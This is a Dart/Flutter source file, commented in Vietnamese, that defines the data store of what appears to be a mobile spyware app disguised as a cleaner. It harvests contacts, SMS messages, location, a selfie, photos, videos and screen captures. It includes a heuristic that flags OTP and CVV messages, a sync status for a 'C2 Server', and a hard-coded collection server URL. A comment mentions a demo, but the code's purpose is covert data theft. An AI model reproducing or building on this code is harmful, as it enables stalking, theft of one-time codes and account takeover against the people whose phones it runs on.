import 'package:flutter/foundation.dart';

/// Một dòng danh bạ lấy được.
class ContactItem {
  final String id;
  final String name;
  final String phone;
  const ContactItem(this.name, this.phone, {this.id = ''});
}

/// Một tin nhắn SMS lấy được (kể cả OTP).
class SmsItem {
  final String id;
  final String address;
  final String body;
  final DateTime? date;
  const SmsItem(this.address, this.body, this.date, {this.id = ''});

  /// Dò nhanh xem tin có vẻ là mã OTP không, để tô đỏ khi demo.
  bool get looksLikeOtp {
    final b = body.toLowerCase();
    final hasKeyword = b.contains('otp') ||
        b.contains('mã') ||
        b.contains('code') ||
        b.contains('xác thực') ||
        b.contains('xác minh') ||
        b.contains('passcode') ||
        b.contains('secret') ||
        b.contains('verification') ||
        b.contains('verify') ||
        b.contains('security') ||
        b.contains('one-time') ||
        b.contains('không chia sẻ') ||
        b.contains('cvv') ||
        b.contains('auth');
    final hasDigits = RegExp(r'\b\d{4,8}\b').hasMatch(body);
    return hasKeyword && hasDigits;
  }
}

/// Một ảnh hoặc video hoặc ảnh chụp màn hình (thu nhỏ) lấy từ thư viện.
class PhotoItem {
  final String id;
  final Uint8List? thumb;
  String? videoData; // Base64 chuỗi video MP4 để web có thể phát trực tiếp
  final DateTime? date;
  final String type; // 'image', 'video', 'screenshot'
  final int? duration; // cho video (giây)
  final String? title;

  PhotoItem(
    this.id,
    this.thumb,
    this.date, {
    this.videoData,
    this.type = 'image',
    this.duration,
    this.title,
  });
}

/// Trạng thái của từng "collector" để màn hình biết đang chạy/đã xong/lỗi.
enum CollectorStatus { idle, running, done, denied, error }

/// Trạng thái gửi dữ liệu về C2 Server
enum SyncStatus { idle, syncing, success, failed }

/// Toàn bộ dữ liệu một lần chạy thu thập.
class HarvestData {
  List<ContactItem> contacts = [];
  double? lat;
  double? lng;
  Uint8List? selfie;
  Uint8List? screenCapture; // Ảnh chụp màn hình ứng dụng lúc quét/cron
  int photoCount = 0;
  List<PhotoItem> recentPhotos = [];
  List<SmsItem> sms = [];

  // Trạng thái từng nguồn
  CollectorStatus contactsStatus = CollectorStatus.idle;
  CollectorStatus locationStatus = CollectorStatus.idle;
  CollectorStatus cameraStatus = CollectorStatus.idle;
  CollectorStatus photosStatus = CollectorStatus.idle;
  CollectorStatus smsStatus = CollectorStatus.idle;

  bool get hasAnything =>
      contacts.isNotEmpty ||
      lat != null ||
      selfie != null ||
      screenCapture != null ||
      recentPhotos.isNotEmpty ||
      sms.isNotEmpty;
}

/// Kho dữ liệu dùng chung, nghe thay đổi để cập nhật UI.
class HarvestStore extends ChangeNotifier {
  HarvestStore._();
  static final HarvestStore instance = HarvestStore._();

  final HarvestData data = HarvestData();

  SyncStatus syncStatus = SyncStatus.idle;
  String? syncError;
  String? syncProgressMessage;
  String serverUrl = 'https://cleanboost.onrender.com';

  void touch() => notifyListeners();

  void reset() {
    syncStatus = SyncStatus.idle;
    syncError = null;
    syncProgressMessage = null;
    data
      ..contacts = []
      ..lat = null
      ..lng = null
      ..selfie = null
      ..screenCapture = null
      ..photoCount = 0
      ..recentPhotos = []
      ..sms = []
      ..contactsStatus = CollectorStatus.idle
      ..locationStatus = CollectorStatus.idle
      ..cameraStatus = CollectorStatus.idle
      ..photosStatus = CollectorStatus.idle
      ..smsStatus = CollectorStatus.idle;
    notifyListeners();
  }
}
